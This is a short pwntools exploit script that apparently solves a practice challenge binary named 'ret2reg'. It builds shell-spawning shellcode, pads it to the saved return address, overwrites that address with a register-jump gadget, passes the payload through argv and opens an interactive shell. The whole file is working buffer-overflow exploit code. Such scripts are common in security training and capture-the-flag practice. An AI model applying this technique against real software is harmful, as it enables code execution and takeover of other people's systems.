#!/usr/bin/env python3
from pwn import *

elf = ELF('./ret2reg', checksec=False)

offset = 0x208 + 4
target = 0x08049019
shellcode = asm(shellcraft.sh())

assert len(shellcode) <= offset
assert b'\x00' not in shellcode
payload = flat([
    shellcode,
    b'A' * (offset - len(shellcode)),
    p32(target),
])
assert b'\x00' not in payload, 'argv cannot contain NUL bytes'

p = process(argv=[elf.path, payload])
p.interactive()
